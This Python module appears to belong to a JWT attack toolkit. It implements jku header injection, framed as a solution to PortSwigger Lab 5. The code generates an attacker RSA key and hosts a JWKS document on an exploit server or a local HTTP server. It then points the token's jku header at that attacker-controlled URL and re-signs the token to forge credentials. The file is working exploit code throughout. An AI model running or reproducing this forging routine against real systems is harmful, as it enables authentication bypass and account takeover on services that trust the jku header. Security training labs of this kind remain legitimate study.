"""E. jku header injection (PortSwigger Lab 5).

Host a JWKS containing our public key at an attacker-controlled, target-reachable
URL, then set the `jku` header to point at it and sign with our private key.

Preferred hosting = the PortSwigger exploit server (in-scope, target can fetch).
Fallback = a local ThreadingHTTPServer (only works if the target can reach you).
"""
from __future__ import annotations

import json

from .. import keys as K
from ..exploit_server import JWKSServer, upload_to_portswigger_exploit_server
from ..jwt_codec import JWT
from .base import Attack, Candidate, Context


class JkuInjection(Attack):
    name = "jku-injection"
    description = "Host attacker JWKS; point jku at it; sign with attacker key."

    def applicable(self, jwt: JWT, ctx: Context) -> bool:
        return jwt.alg.upper().startswith(("RS", "PS")) or jwt.alg == ""

    def forge(self, jwt: JWT, ctx: Context) -> list[Candidate]:
        priv = K.gen_rsa()
        kid = K.new_kid()
        jwk = K.rsa_public_jwk(priv.public_key(), kid=kid)
        jwks_body = json.dumps(K.jwks_document(jwk))

        jku_url: str | None = None
        server: JWKSServer | None = None

        if ctx.exploit_server_url:
            try:
                jku_url = upload_to_portswigger_exploit_server(
                    ctx.exploit_server_url, jwks_body, path="/jwks.json", client=ctx.client
                )
                ctx.say(f"[jku] hosted JWKS on exploit server: {jku_url}")
            except Exception as e:  # noqa: BLE001
                ctx.say(f"[jku] exploit-server upload failed: {e}")

        if not jku_url:
            server = JWKSServer(
                K.jwks_document(jwk), host=ctx.local_jwks_host, port=ctx.local_jwks_port
            ).start()
            jku_url = server.url
            ctx.oob_servers.append(server)  # scanner can check .was_fetched()
            ctx.say(f"[jku] hosting JWKS locally at {jku_url} "
                    "(target must be able to reach this host)")

        header = dict(jwt.header)
        header["alg"] = "RS256"
        header["kid"] = kid
        header["jku"] = jku_url
        forged = JWT(header=header, payload=self._payload(jwt, ctx))
        token = forged.resign(alg="RS256", key=priv)

        # NOTE: we intentionally keep the local server alive; the runner tests the
        # candidate immediately after forge() returns. Server is a daemon thread.
        return [Candidate(token=token, attack=self.name, note=f"jku={jku_url}")]
